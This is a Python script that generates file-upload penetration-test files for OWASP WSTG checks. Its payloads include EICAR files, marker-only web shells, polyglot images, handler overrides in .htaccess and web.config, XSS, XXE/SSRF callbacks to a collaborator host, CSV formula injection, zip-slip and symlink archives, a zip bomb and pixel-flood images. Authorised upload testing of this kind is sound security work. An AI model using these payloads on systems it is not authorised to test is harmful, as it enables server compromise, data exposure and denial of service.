#!/usr/bin/env python3
"""
Generate harmless test files for upload testing (OWASP WSTG-BUSL-09 / BUSL-08).

Usage:
    python3 generate_test_files.py [--collab YOUR.oastify.com] [--bomb-mb 100] [--out out]

All payloads are proof-of-concept only:
  - RCE marker prints UPLOAD_49 (no command execution)
  - XSS uses alert(document.domain)
  - XXE / SSRF use out-of-band callbacks only
  - AV tests use the EICAR standard test string
Zip bomb and pixel flood are DoS tests: run on QA / with written approval only.
"""
import argparse, base64, io, os, struct, zipfile, zlib, tarfile

EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
PHP = b"<?php echo 'UPLOAD_'.(7*7); ?>"
ASP = b'<% Response.Write("UPLOAD_" & 7*7) %>'
JSP = b'<% out.print("UPLOAD_" + (7*7)); %>'
GIF_1x1 = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")
PNG_1x1 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==")
JPG_MIN = base64.b64decode(
    "/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////////////////////////////////////////////////////////////"
    "wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAAA//EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AN//Z")


def w(out, name, data, mode="wb"):
    p = os.path.join(out, name)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, mode) as f:
        f.write(data)


def png_chunk(t, d):
    return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)


def jpg_with_comment(comment):
    # insert COM (0xFFFE) segment right after SOI
    return JPG_MIN[:2] + b"\xFF\xFE" + struct.pack(">H", len(comment) + 2) + comment + JPG_MIN[2:]


def docx(xml_body):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml",
                   '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                   '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                   '<Default Extension="xml" ContentType="application/xml"/>'
                   '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>')
        z.writestr("_rels/.rels",
                   '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                   '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>')
        z.writestr("word/document.xml", xml_body)
    return b.getvalue()


def xlsx(collab):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml",
                   f'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "http://{collab}/xlsx-ct">]>'
                   '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">&xxe;'
                   '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>')
        z.writestr("xl/workbook.xml",
                   f'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "http://{collab}/xlsx-wb">]>'
                   '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets>&xxe;</sheets></workbook>')
    return b.getvalue()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--collab", default="COLLABORATOR")
    ap.add_argument("--bomb-mb", type=int, default=100, help="uncompressed size of zip bomb (QA only)")
    ap.add_argument("--out", default="out")
    a = ap.parse_args()
    o, c = a.out, a.collab

    # 1. Malware / AV detection (WSTG generic method + malicious file test)
    for n in ["eicar.com", "eicar.txt", "eicar.exe", "eicar.jpg", "eicar.pdf", "eicar.docx"]:
        w(o, f"av/{n}", EICAR)
    for n, arc in [("eicar.zip", 1), ("eicar_nested.zip", 2)]:
        data = EICAR
        for i in range(arc):
            b = io.BytesIO()
            with zipfile.ZipFile(b, "w") as z:
                z.writestr("eicar.com" if i == 0 else "inner.zip", data)
            data = b.getvalue()
        w(o, f"av/{n}", data)
    # password-protected zip (scanner can't open it): create manually with `zip -P infected eicar_pw.zip eicar.com`
    w(o, "av/eicar_html_embed.html",
      b"<html><body><a download='eicar.com' href='data:application/octet-stream;base64," + base64.b64encode(EICAR) + b"'>x</a></body></html>")
    w(o, "av/fake_exe.jpg", b"MZ" + b"\x00" * 58 + b"\x40\x00\x00\x00" + b"PE\x00\x00" + b"\x00" * 64)  # PE header in .jpg

    # 2. Web shell / backdoor test (marker only)
    for n, d in [("rce/test.php", PHP), ("rce/test.phtml", PHP), ("rce/test.php5", PHP), ("rce/test.phar", PHP),
                 ("rce/test.asp", ASP), ("rce/test.asa", ASP), ("rce/test.cer", ASP),
                 ("rce/test.aspx", b'<%@ Page Language="C#" %><% Response.Write("UPLOAD_" + (7*7)); %>'),
                 ("rce/test.jsp", JSP), ("rce/test.jspx",
                  b'<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.0"><jsp:expression>"UPLOAD_" + (7*7)</jsp:expression></jsp:root>'),
                 ("rce/test.shtml", b'<!--#echo var="DOCUMENT_NAME" -->'),
                 ("rce/test.cfm", b"<cfoutput>UPLOAD_#7*7#</cfoutput>"),
                 ("rce/.htaccess", b"AddType application/x-httpd-php .jpg\n"),
                 ("rce/.user.ini", b"auto_prepend_file=test.jpg\n"),
                 ("rce/web.config",
                  b'<?xml version="1.0"?><configuration><system.webServer><handlers accessPolicy="Read, Script, Write">'
                  b'<add name="t" path="*.config" verb="*" modules="IsapiModule" scriptProcessor="%windir%\\system32\\inetsrv\\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64"/>'
                  b'</handlers><security><requestFiltering><fileExtensions><remove fileExtension=".config"/></fileExtensions>'
                  b'<hiddenSegments><remove segment="web.config"/></hiddenSegments></requestFiltering></security></system.webServer></configuration>'
                  b'<!-- <% Response.Write("UPLOAD_" & 7*7) %> -->')]:
        w(o, n, d)

    # 3. Polyglots: valid image + server-side marker (magic-byte / getimagesize bypass)
    w(o, "polyglot/test.gif", GIF_1x1 + PHP)
    w(o, "polyglot/test.gif.php", GIF_1x1 + PHP)
    w(o, "polyglot/test.png", PNG_1x1 + PHP)
    w(o, "polyglot/test.php.png", PNG_1x1 + PHP)
    w(o, "polyglot/test_comment.jpg", jpg_with_comment(PHP))
    w(o, "polyglot/test_comment.php.jpg", jpg_with_comment(PHP))
    png_text = PNG_1x1[:33] + png_chunk(b"tEXt", b"Comment\x00" + PHP) + PNG_1x1[33:]
    w(o, "polyglot/test_text_chunk.png", png_text)  # survives some re-encoders that keep metadata
    w(o, "polyglot/test.pdf", b"%PDF-1.4\n" + PHP + b"\n%%EOF")

    # 4. Invalid files with acceptable extension (WSTG invalid file test)
    w(o, "invalid/empty.jpg", b"")
    w(o, "invalid/text.jpg", b"this is not an image")
    w(o, "invalid/html.png", b"<html><script>alert(document.domain)</script></html>")
    w(o, "invalid/truncated.png", PNG_1x1[:20])
    w(o, "invalid/wrong_magic.pdf", b"GIF89a not a pdf")
    w(o, "invalid/corrupt.zip", b"PK\x03\x04" + os.urandom(64))
    w(o, "invalid/corrupt.docx", b"PK\x03\x04" + os.urandom(64))
    w(o, "invalid/utf16_bom.txt", "﻿<script>alert(document.domain)</script>".encode("utf-16"))

    # 5. Client-side / XSS
    w(o, "xss/test.svg", b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>')
    w(o, "xss/test.html", b"<script>alert(document.domain)</script>")
    w(o, "xss/test.xhtml", b'<html xmlns="http://www.w3.org/1999/xhtml"><script>alert(document.domain)</script></html>')
    w(o, "xss/test.xml", b'<?xml version="1.0"?><x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(document.domain)</x:script>')
    w(o, "xss/test.pdf",
      b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R/OpenAction<</S/JavaScript/JS(app.alert(1))>>>>endobj\n"
      b"2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]>>endobj\n"
      b"trailer<</Root 1 0 R>>\n%%EOF")
    w(o, "xss/test.csv", f'=1+1,=HYPERLINK("http://{c}/csv","click"),@SUM(1+1)\n'.encode())

    # 6. XXE / SSRF (out-of-band only)
    w(o, "xxe/test.svg", f'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "http://{c}/svg">]>'
                         f'<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>'.encode())
    w(o, "xxe/test.xml", f'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY % p SYSTEM "http://{c}/xml"> %p;]><x/>'.encode())
    w(o, "xxe/ssrf_image.svg", f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">'
                               f'<image xlink:href="http://{c}/svg-img"/></svg>'.encode())
    w(o, "xxe/test.docx", docx(f'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "http://{c}/docx">]>'
                               '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
                               '<w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>'))
    w(o, "xxe/test.xlsx", xlsx(c))
    w(o, "xxe/test_ssrf.html", f'<html><body><img src="http://{c}/html-render"><iframe src="http://{c}/iframe"></iframe></body></html>'.encode())

    # 7. Archive attacks (WSTG zip path traversal + zip bomb)
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("../../../../../../tmp/zipslip_test.txt", b"ZIPSLIP_MARKER")
        z.writestr("..\\..\\..\\..\\zipslip_win.txt", b"ZIPSLIP_MARKER")
        z.writestr("../../../../var/www/html/zipslip.php", PHP)
        z.writestr("safe.txt", b"ok")
    w(o, "archive/zipslip.zip", b.getvalue())
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w") as t:
        d = b"ZIPSLIP_MARKER"
        ti = tarfile.TarInfo("../../../../tmp/tarslip_test.txt"); ti.size = len(d); t.addfile(ti, io.BytesIO(d))
    w(o, "archive/tarslip.tar", b.getvalue())
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        zi = zipfile.ZipInfo("link_to_hostname.txt")
        zi.create_system = 3
        zi.external_attr = (0o120777 << 16)  # symlink
        z.writestr(zi, "/etc/hostname")
    w(o, "archive/symlink.zip", b.getvalue())
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        with z.open("zeros.bin", "w", force_zip64=True) as f:
            chunk = b"\x00" * (1024 * 1024)
            for _ in range(a.bomb_mb):
                f.write(chunk)
    w(o, f"archive/zipbomb_{a.bomb_mb}MB.zip", b.getvalue())
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for i in range(10000):
            z.writestr(f"f{i}.txt", b"")
    w(o, "archive/many_entries.zip", b.getvalue())

    # 8. Image DoS (pixel flood / decompression) - QA only
    ihdr = png_chunk(b"IHDR", struct.pack(">IIBBBBB", 64000, 64000, 8, 2, 0, 0, 0))
    idat = png_chunk(b"IDAT", zlib.compress(b"\x00" * 1024))
    w(o, "dos/pixel_flood.png", b"\x89PNG\r\n\x1a\n" + ihdr + idat + png_chunk(b"IEND", b""))
    w(o, "dos/pixel_flood.gif", b"GIF89a" + struct.pack("<HH", 65535, 65535) + GIF_1x1[10:])

    count = sum(len(f) for _, _, f in os.walk(o))
    print(f"[+] {count} files written to ./{o}  (collaborator: {c})")


if __name__ == "__main__":
    main()
